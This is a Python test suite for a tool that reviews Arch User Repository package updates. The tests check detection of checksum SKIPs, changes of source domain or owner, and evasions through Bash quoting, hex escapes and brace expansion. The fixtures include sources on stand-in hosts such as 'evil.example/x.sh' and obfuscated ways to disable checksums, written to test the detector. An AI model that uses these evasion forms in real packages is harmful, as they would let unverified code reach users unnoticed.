        old = "pkgname=x\nsource=(https://good.example.org/a.tar.gz)\nsha256sums=(aaaa)\n"
        new = "pkgname=x\nsource=(https://good.example.org/a.tar.gz)\nsha256sums=($$'\\' SKIP '' $'\\'' )\n"

        for mode, findings in self.results(old, new, ("checksum-skip",)).items():
            with self.subTest(mode=mode):
                self.assertEqual([f[:3] for f in findings], [("checksum-skip-added", "HIGH", 3)])

    def test_braced_hex_escape_hides_neither_a_skip_nor_a_source(self) -> None:
        for mode, findings in self.results(
            self.BRACE_OLD, f"{self.BRACE_OLD}sha256sums+=($'\\x{{53}}KIP')\n", ("checksum-skip",)
        ).items():
            with self.subTest(mode=mode):
                self.assertEqual([f[:3] for f in findings], [("checksum-skip-added", "HIGH", 4)])
        new = "pkgname=x\nsource=($'git+\\x{68}ttps://evil.example/y')\nsha256sums=(abc)\n"
        for mode, findings in self.results(self.BRACE_OLD, new, ("source-",)).items():
            with self.subTest(mode=mode):
                self.assertIn("git+https://evil.example/y", [f[4] for f in findings])

    def test_names_in_a_brace_group_with_quoted_blanks_or_operators_are_read(self) -> None:
        for form in (
            "declare {'a b',sha256sums}[0]=SKIP", 'declare {sha256sums,"x y"}=SKIP', "local {a\\ b,sha256sums}=SKIP",
            "declare {'a;b',sha256sums}[0]=SKIP", 'declare {"a|b",sha256sums}[0]=SKIP',
        ):
            with self.subTest(form=form):
                self.assert_both_modes(
                    self.BRACE_OLD, f"{self.BRACE_OLD}{form}\n", [("checksum-skip-added", "HIGH", 4, "abc", "SKIP")],
                    ("checksum-",),
                )

    def test_oversized_name_in_a_declaration_is_reported(self) -> None:
        # One of the 2 ** 16 words of ``{source,x}{,}...`` assigns ``source``.
        name = "{source,x}" + "{,}" * 15
        for form in (f"declare {name}=(a)", f"declare {name}[0]=a", f"typeset -a {name}=a"):
            with self.subTest(form=form):
                for mode, findings in self.results(self.BRACE_OLD, f"{self.BRACE_OLD}{form}\n", ("array-",)).items():
                    with self.subTest(mode=mode):
                        self.assertEqual([f[:3] for f in findings], [("array-expansion-too-large", "MEDIUM", 4)])

    def test_expansion_limit_holds_for_the_whole_file_in_an_update(self) -> None:
        new = self.BRACE_OLD + "source+=({1..9999})\n" * 30

        # The first line fits; the 29 others are read as written, and reported once, on the first of them.
        self.assert_both_modes(
            self.BRACE_OLD, new, [("array-expansion-too-large", "MEDIUM", 5, None, "{1..9999}")], ("array-",)
        )
        for mode, findings in self.results(self.BRACE_OLD, new, ("array-",), messages=True).items():
            with self.subTest(mode=mode):
                self.assertEqual(len(findings), 1)
                self.assertIn("28 more words in this file were also read as written", findings[0][5])

    def test_words_over_the_limit_of_their_array_are_still_reported_one_by_one_in_an_update(self) -> None:
        big = "{a,b}" * 40
        new = f"{self.BRACE_OLD}source+=({big})\nsource+=({{1..9999}})\nsource+=({{1..9999}})\nsource+=({{1..9999}})\n"

        self.assert_both_modes(
            self.BRACE_OLD, new,
            [
                ("array-expansion-too-large", "MEDIUM", 4, None, big),
                ("array-expansion-too-large", "MEDIUM", 6, None, "{1..9999}"),
            ],
            ("array-",),
        )

    def test_many_words_read_as_written_in_an_update_make_few_findings(self) -> None:
        new = self.BRACE_OLD + "sha256sums+=({a,b})\n" * 6_000

        started = time.monotonic()
        results = self.results(self.BRACE_OLD, new, ("array-",))
        self.assertLess(time.monotonic() - started, 20)
        for mode, findings in results.items():
            with self.subTest(mode=mode):
                self.assertEqual([f[:3] for f in findings], [("array-expansion-too-large", "MEDIUM", 5004)])

    OVERSIZED_SKIP_OLD = (
        "pkgname=x\npkgver=1\nsource=(https://good.example.org/a-1.tar.gz)\nsha256sums=(abc)\n"
        "sha256sums+=({1..99999} SKIP)\n"
    )

    def test_unchanged_oversized_array_is_reported_when_the_sources_change(self) -> None:
        new = self.OVERSIZED_SKIP_OLD.replace("a-1.tar.gz", "a-2.tar.gz")
        # Read as ``1`` and ``99999``, the array would otherwise hide that ``SKIP`` now covers a changed source.
        for mode, findings in self.results(self.OVERSIZED_SKIP_OLD, new, ("array-",)).items():
            with self.subTest(mode=mode):
                self.assertEqual(
                    [f[:3] for f in findings], [("array-expansion-too-large", "MEDIUM", 5)]
                )
        for other in (new.replace("sha256sums=(abc)", "sha256sums=(def)"), new.replace("a-2.tar.gz)", "a-2.tar.gz b.tar.gz)")):
            with self.subTest(other=other[-60:]):
                for mode, findings in self.results(self.OVERSIZED_SKIP_OLD, other, ("array-",)).items():
                    with self.subTest(mode=mode):
                        self.assertEqual([f[:3] for f in findings], [("array-expansion-too-large", "MEDIUM", 5)])

    def test_unchanged_oversized_array_is_not_reported_for_changes_outside_the_arrays(self) -> None:
        new = self.OVERSIZED_SKIP_OLD.replace("pkgver=1", "pkgver=2")

        self.assert_both_modes(self.OVERSIZED_SKIP_OLD, new, [], ("array-",))

    def test_changed_oversized_array_is_reported_once_when_the_sources_change(self) -> None:
        old = self.OVERSIZED_SKIP_OLD
        new = old.replace("a-1.tar.gz", "a-2.tar.gz").replace("99999} SKIP", "99998} SKIP")

        self.assert_both_modes(old, new, [("array-expansion-too-large", "MEDIUM", 5, None, "1")], ("array-",))

    def test_ansi_c_quoted_name_in_the_baseline_is_read_in_both_files(self) -> None:
        old = f"{self.BRACE_OLD}declare sha256s$'ums'[0]=def\n"
        new = f"{self.BRACE_OLD}declare sha256s$'ums'[0]=SKIP\n"

        self.assert_both_modes(old, new, [("checksum-skip-added", "HIGH", 4, "def", "SKIP")], ("checksum-",))


class LookalikePkgbuildUpdateReviewTests(TempRootTestCase):
    """A file named like ``PKGBUILD x`` must not mix into the real PKGBUILD state."""

    def review(self, old_files: dict[str, str], new_files: dict[str, str]):
        def write(directory: Path, files: dict[str, str]) -> None:
            directory.mkdir(parents=True, exist_ok=True)
            for name, text in files.items():
                (directory / name).write_text(text, encoding="utf-8")

        cache = AurCache(Path(tempfile.mkdtemp(dir=self.root)), fetcher=lambda _update, target: write(target, new_files))
        write(cache.baseline_dir("example-bin"), old_files)
        (cache.baseline_dir("example-bin") / ".aur-sentinel-baseline-version").write_text("1.0-1", encoding="utf-8")
        result = review_updates(
            [AurUpdate("example-bin", "1.0-1", "1.1-1")],
            cache,
            aur_package_checker=lambda package: False,
        )
        self.assertFalse(result.analysis_incomplete)
        return result

    @staticmethod
    def pkgbuild(pkgver: str, url: str) -> str:
        return f"pkgname=example-bin\npkgver={pkgver}\npkgrel=1\nsource=({url})\nsha256sums=('abc')\n"

    def test_deleted_lookalike_file_does_not_hide_a_source_domain_change(self) -> None:
        result = self.review(
            {
                "PKGBUILD": self.pkgbuild("1.0", "https://good.example.org/a.tar.gz"),
                "PKGBUILD x": "source=(https://evil.example.net/a.tar.gz)\n",
            },
            {"PKGBUILD": self.pkgbuild("1.1", "https://evil.example.net/a.tar.gz")},
        )

        found = [(f.filename, f.severity) for f in result.findings if f.rule_id == "source-domain-changed"]
        self.assertEqual(found, [("PKGBUILD", Severity.HIGH)])

    def test_source_added_only_in_srcinfo_is_reported(self) -> None:
        srcinfo = "pkgbase = example-bin\n\tpkgver = {v}\n\tsource = https://good.example.org/a.tar.gz\n"
        result = self.review(
            {"PKGBUILD": self.pkgbuild("1.0", "https://good.example.org/a.tar.gz"), ".SRCINFO": srcinfo.format(v="1.0")},
            {
                "PKGBUILD": self.pkgbuild("1.1", 'https://good.example.org/a.tar.gz "$_extra"'),
                ".SRCINFO": srcinfo.format(v="1.1") + "\tsource = https://evil.example.net/x.tar.gz\n",
            },
        )

        found = [(f.filename, f.new_value) for f in result.findings if f.rule_id == "source-url-added"]
        self.assertIn((".SRCINFO", "https://evil.example.net/x.tar.gz"), found)

    def test_unchanged_pkgbuild_with_an_edited_lookalike_file_has_no_array_findings(self) -> None:
        pkgbuild = self.pkgbuild("1.0", "https://good.example.org/a.tar.gz")
        result = self.review(
            {"PKGBUILD": pkgbuild, "PKGBUILD x": "source=(https://good.example.org/a.tar.gz)\n"},
            {"PKGBUILD": pkgbuild, "PKGBUILD x": "source=(https://evil.example.net/a.tar.gz)\n"},
        )

        self.assertEqual(
            [f.rule_id for f in result.findings if f.rule_id.startswith(("source-", "checksum-", "https-"))],
            [],
        )


class CutQuoteDiffTests(unittest.TestCase):
    """In ``--diff`` a quote the hunk ends inside leaves the start of a URL visible; only a complete host is read."""

    OLD = (
        "source=(\n  'https://good.example/a.tar.gz'\n  'https://github.com/good/repo/a.tar.gz'\n"
        "  b\n  c\n  d\n  e\n  f\n)\nsha256sums=(SKIP SKIP SKIP SKIP SKIP SKIP SKIP)\n"
    )

    @staticmethod
    def findings(old: str, new: str):
        diff = "".join(
            difflib.unified_diff(old.splitlines(True), new.splitlines(True), "a/PKGBUILD", "b/PKGBUILD")
        )
        return scan_diff_text(diff, filename="PKGBUILD")

    def replaced(self, number: int, line: str) -> str:
        lines = self.OLD.splitlines(True)
        lines[number] = line
        return "".join(lines)

    def inserted(self, line: str) -> str:
        lines = self.OLD.splitlines(True)
        lines.insert(3, line)
        return "".join(lines)

    def test_added_url_cut_by_the_end_of_the_hunk_is_reported(self) -> None:
        for quote in ("'", '"'):
            with self.subTest(quote=quote):
                findings = self.findings(self.OLD, self.inserted(f"  {quote}https://evil.example/x.sh\n"))

                added = [finding for finding in findings if finding.rule_id == "source-url-added"]
                # The newlines the open quote keeps, and the lines after the first, are not part of the URL read.
                self.assertIn("https://evil.example/x.sh", {finding.new_value for finding in added})

    def test_replaced_domain_and_owner_in_a_cut_url_are_reported(self) -> None:
        domain = self.findings(self.OLD, self.replaced(1, "  'https://evil.example/a.tar.gz\n"))
        owner = self.findings(self.OLD, self.replaced(2, "  'https://github.com/evil/repo/a.tar.gz\n"))

        self.assertIn("source-domain-changed", {finding.rule_id for finding in domain})
        self.assertIn("source-owner-changed", {finding.rule_id for finding in owner})

    def test_url_cut_before_its_host_ends_or_by_a_continuation_is_not_read(self) -> None:
        old = "source=(\n  'https://good.example/a.tar.gz'\n  b\n)\n"
        cases = (
            '  "https://exa\\\n',  # the continuation joins the next line to the host
            '  "https://evil.example/x.sh\\\n',
            "  'https://evil.example\n",  # no slash closes the host
            "  [1]='https://evil.example/x.sh\n",  # a subscript
            "  https://{evil,\"good}.example/x\n",  # a brace expansion runs before the quote is removed
        )
        for line in cases:
            with self.subTest(line=line):
                findings = self.findings(old, old.replace(")\n", line))

                self.assertNotIn("source-domain-changed", {finding.rule_id for finding in findings})
                values = [finding.new_value or "" for finding in findings]
                self.assertFalse(any("evil" in value or "https://ex" in value for value in values))

    def test_url_kept_on_the_old_side_does_not_hide_what_the_reading_without_it_reports(self) -> None:
        # Only the Bash reading sees this URL: the old side leaves its double quote open, so its URL is cut and kept,
        # and it shares a host with the new one that the new side closes. Paired, they say nothing; the reading that
        # drops a cut URL, as before, still reports the new one as added.
        old = "source=(\n  SKIP \"https://good.example/a.tar.gz' \n  ' unset -v 'b2sums[0]' https://x.org/y\\\n)\n"
        new = "source=(\n  SKIP \"https://good.example/a.tar.gz' \n  b\n  ' unset -v 'b2sums[0]' https://x.org/y\\\n  \"\n"

        findings = self.findings(old, new)

        self.assertEqual({finding.rule_id for finding in findings}, {"source-url-added"})

    def test_cut_word_that_both_sides_share_is_not_reported(self) -> None:
        old = self.OLD.replace("  b\n", "  'https://same.example/x.sh\n  b\n")
        new = old.replace("  e\n", "  e2\n")

        findings = self.findings(old, new)

        self.assertFalse(any("same.example" in (finding.new_value or "") for finding in findings))
